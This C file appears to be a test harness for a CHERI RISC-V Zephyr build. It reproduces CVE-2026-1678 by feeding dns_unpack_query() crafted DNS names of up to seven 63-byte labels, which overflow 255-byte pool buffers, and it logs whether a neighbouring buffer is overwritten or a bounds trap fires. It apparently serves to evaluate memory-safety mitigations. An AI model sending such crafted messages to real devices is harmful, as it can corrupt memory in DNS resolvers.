/*
 * R25, class A (original function) for CVE-2026-1678: dns_unpack_query() of the source tree of the port
 * (subsys/net/lib/dns/dns_pack.c, unmodified) unpacks the name of a crafted DNS message into a buffer of a pool
 * defined as dns_qname_pool in resolve.c: 2 buffers of 255 bytes. The resolver and the sockets are not built.
 * The message holds LABELS labels of 63 bytes: the unpacked name takes 64 bytes per label.
 */
#include <zephyr/kernel.h>
#include <zephyr/net_buf.h>
#include <string.h>
#include "dns_pack.h"

NET_BUF_POOL_DEFINE(dns_qname_pool, 2, 255, 0, NULL);

static volatile int trapped;
static volatile unsigned long t_mcause, t_mtval, t_mtval2;
void k_sys_fatal_error_handler(unsigned int reason, const struct arch_esf *esf)
{
	unsigned long v;

	ARG_UNUSED(reason); ARG_UNUSED(esf);
	if (!trapped) {
		__asm__ volatile("csrr %0, mcause" : "=r"(v)); t_mcause = v;
		__asm__ volatile("csrr %0, mtval" : "=r"(v)); t_mtval = v;
		__asm__ volatile("csrr %0, mtval2" : "=r"(v)); t_mtval2 = v;
	}
	trapped = 1;
}
#define LEN(p)  ((unsigned long)__builtin_cheri_length_get(p))

static uint8_t msg[1024];
static struct net_buf *volatile held[2];
static volatile int slot, labels, ret, used;
static volatile long cap_len;

static void body(void)
{
	struct dns_msg_t dns = DNS_MSG_INIT(msg, 0);
	struct net_buf *t = NULL;
	enum dns_rr_type qtype; enum dns_class qclass;
	int n = 12;

	memset(msg, 0, sizeof(msg));
	for (int i = 0; i < labels; i++) { msg[n++] = 63; memset(&msg[n], 'a' + i, 63); n += 63; }
	msg[n++] = 0; msg[n++] = 0; msg[n++] = 1; msg[n++] = 0; msg[n++] = 1; /* end of name, type A, class IN */
	dns.msg_size = n; dns.query_offset = 12;
	for (int i = 0; i < 2; i++) { held[i] = net_buf_alloc(&dns_qname_pool, K_NO_WAIT); }
	for (int i = 0; i < 2; i++) { if (held[i] != NULL) { memset(held[i]->data, 0x11, 255); if (net_buf_id(held[i]) == slot) { t = held[i]; } } }
	if (t == NULL) { return; }
	cap_len = LEN(t->data);
	ret = dns_unpack_query(&dns, t, &qtype, &qclass);
	used = t->len;
}

K_THREAD_STACK_DEFINE(stk, 16384); static struct k_thread th;
static void entry(void *a, void *b, void *c) { ARG_UNUSED(a); ARG_UNUSED(b); ARG_UNUSED(c); body(); }

int main(void)
{
	static const int lab[] = { 3, 4, 5, 7 };

#ifdef NETBUF_CHERI_BOUNDS
	printk("MODE|per_buffer_bounds\n");
#else
	printk("MODE|as_is\n");
#endif
	for (int s = 0; s < 2; s++) {
		for (size_t k = 0; k < ARRAY_SIZE(lab); k++) {
			int neigh = -1;

			trapped = 0; t_mcause = t_mtval = t_mtval2 = 0; slot = s; labels = lab[k]; ret = -9999; used = -1; cap_len = -1;
			k_thread_create(&th, stk, K_THREAD_STACK_SIZEOF(stk), entry, NULL, NULL, NULL, 5, 0, K_NO_WAIT);
			k_thread_join(&th, K_SECONDS(10));
			for (int i = 0; i < 2; i++) {
				if (held[i] != NULL && net_buf_id(held[i]) == s + 1) { neigh = (held[i]->__buf[0] != 0x11); }
			}
			for (int i = 0; i < 2; i++) { if (held[i] != NULL) { net_buf_unref(held[i]); held[i] = NULL; } }
			printk("DNS|CVE-2026-1678|dns_unpack_query|pool=2x255|slot=%d|labels=%d|name_bytes=%d|cap_len=%ld|return=%d|buf_len_after=%d|neighbour_written=%d|outcome=%s|mcause=%lx|mtval=%lx|mtval2=%lx\n",
			       s, lab[k], 64 * lab[k], cap_len, ret, used, neigh, trapped ? "trap" : "no trap", t_mcause, t_mtval, t_mtval2);
		}
	}
	printk("DONE|dns\n");
	return 0;
}
